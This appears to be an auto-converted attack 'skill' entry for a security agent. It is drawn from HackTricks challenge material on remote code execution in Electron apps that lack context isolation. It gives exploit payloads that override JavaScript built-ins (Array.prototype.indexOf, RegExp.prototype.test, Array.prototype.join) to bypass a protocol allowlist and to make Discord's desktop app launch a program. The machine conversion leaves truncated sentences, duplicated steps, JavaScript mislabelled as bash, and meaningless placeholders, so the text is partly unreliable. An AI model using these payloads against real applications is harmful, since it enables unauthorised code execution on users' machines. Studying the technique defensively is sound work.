---
id: challenge-electron-contextisolation-rce-via-preload-code-e368ad
name: Electron contextIsolation RCE via preload code
description: Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and execute the calc. Final exploit: Check the original slides for other ways to execute programs without 
category: web
triggers: [electron contextisolation rce via preload code, xss, unknown, electron, contextisolation, rce, preload, code]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-5998e6d34671
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Electron contextIsolation RCE via preload code

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-5998e6d34671.json` (`TECH-CD702FC9203AE5DE`)
**Source validation:** `imported`

## When to use

- Electron contextIsolation RCE via preload code
- xss
- Unknown

## Steps

### 1. Example 1

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and ex Documented artifact: Array.prototype.indexOf = function(){ return 1337; }

**Expected:** return 1337 always, the attacker can bypass the protection and execute the calc.

### 2. Example 1 (command 2)

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30 This code open http(s) links with default browser: Something like file:///C:/Windows/systemd32/calc.exe could be used to execute a calc, the SAFE_PROTOCOLS.indexOf is preventing it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation: As the call to SAFE_PROTOCOLS.indexOf will return 1337 always, the attacker can bypass the protection and ex Documented artifact: Array.prototype.indexOf = function(){ return 1337; } CLICK

**Expected:** return 1337 always, the attacker can bypass the protection and execute the calc.

### 3. Example 2: Discord App RCE

Example from https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1 When checking the preload scripts, I found that Discord exposes the function, which allows some allowed modules to be called via DiscordNative.nativeModules.requireModule('MODULE-NAME'), into the web page.\ Here, I couldn't use modules that can be used for RCE directly, such as _child\_process_ module, but I found a code where RCE can be achieved by overriding the JavaScript built-in methods and interfering with the execution

```bash
RegExp.prototype.test=function(){
    return false;
}
Array.prototype.join=function(){
    return "calc";
}
DiscordNative.nativeModules.requireModule('discord_utils').getGPUDriverVersions();
```

### 4. Example 2: Discord App RCE (command 2)

Example from https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1 When checking the preload scripts, I found that Discord exposes the function, which allows some allowed modules to be called via DiscordNative.nativeModules.requireModule('MODULE-NAME'), into the web page.\ Here, I couldn't use modules that can be used for RCE directly, such as _child\_process_ module, but I found a code where RCE can be achieved by overriding the JavaScript built-in methods and interfering with the execution

```bash
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== 'win32') {
    return {};
  }

  const result = {};
  const nvidiaSmiPath = `${process.env['ProgramW6432']}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`;

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []));
  } catch (e) {
    result.nvidia = {error: e.toString()};
  }

  return result;
};
```

## Placeholders to review

`NVIDIA`, `NVSMI`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
